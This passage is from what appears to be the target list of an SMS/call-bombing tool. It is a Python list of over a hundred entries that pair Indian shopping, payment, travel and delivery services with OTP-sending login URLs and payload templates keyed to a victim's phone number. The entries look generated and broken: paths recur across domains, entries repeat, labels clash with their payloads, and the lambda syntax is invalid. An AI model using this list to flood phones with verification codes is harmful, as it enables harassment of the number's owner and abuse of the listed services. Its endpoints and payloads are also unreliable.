    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik Call', 'url': 'https://gokwik.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Oyorooms Call', 'url': 'https://oyorooms.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': '1Mg SMS', 'url': 'https://1mg.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Amazon Call', 'url': 'https://amazon.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pokerbaazi WhatsApp', 'url': 'https://pokerbaazi.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Flipkart Call', 'url': 'https://flipkart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Instamart WhatsApp', 'url': 'https://instamart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Swiggy Call', 'url': 'https://swiggy.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Pokerbaazi Call', 'url': 'https://pokerbaazi.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': '1Mg WhatsApp', 'url': 'https://1mg.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zivame SMS', 'url': 'https://zivame.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Makemytrip Call', 'url': 'https://makemytrip.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zivame SMS', 'url': 'https://zivame.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Amazon SMS', 'url': 'https://amazon.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Makemytrip WhatsApp', 'url': 'https://makemytrip.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Instamart Call', 'url': 'https://instamart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Api-Gateway WhatsApp', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik SMS', 'url': 'https://gokwik.co/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zivame SMS', 'url': 'https://zivame.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo SMS', 'url': 'https://goibibo.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Tatacapital Call', 'url': 'https://tatacapital.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Gokwik Call', 'url': 'https://gokwik.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': '1Mg SMS', 'url': 'https://1mg.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Api-Gateway WhatsApp', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Swiggy WhatsApp', 'url': 'https://swiggy.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Meesho Call', 'url': 'https://meesho.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Api-Gateway SMS', 'url': 'https://api-gateway.juno.lenskart.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zomato WhatsApp', 'url': 'https://zomato.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Myntra WhatsApp', 'url': 'https://myntra.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Api-Gateway SMS', 'url': 'https://api-gateway.juno.lenskart.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Gokwik Call', 'url': 'https://gokwik.co/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Tatacapital Call', 'url': 'https://tatacapital.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Nykaa Call', 'url': 'https://nykaa.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Amazon SMS', 'url': 'https://amazon.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart Call', 'url': 'https://flipkart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Paytm Call', 'url': 'https://paytm.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Dmart WhatsApp', 'url': 'https://dmart.ready.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pokerbaazi WhatsApp', 'url': 'https://pokerbaazi.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Olacabs Call', 'url': 'https://olacabs.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Pharmeasy SMS', 'url': 'https://pharmeasy.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit Call', 'url': 'https://wakefit.co/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Api-Gateway Call', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Makemytrip Call', 'url': 'https://makemytrip.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Dmart Call', 'url': 'https://dmart.ready.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Dmart WhatsApp', 'url': 'https://dmart.ready.in/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Goibibo SMS', 'url': 'https://goibibo.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Jupiter WhatsApp', 'url': 'https://jupiter.money/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Api-Gateway WhatsApp', 'url': 'https://api-gateway.juno.lenskart.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Instamart Call', 'url': 'https://instamart.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Amazon WhatsApp', 'url': 'https://amazon.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
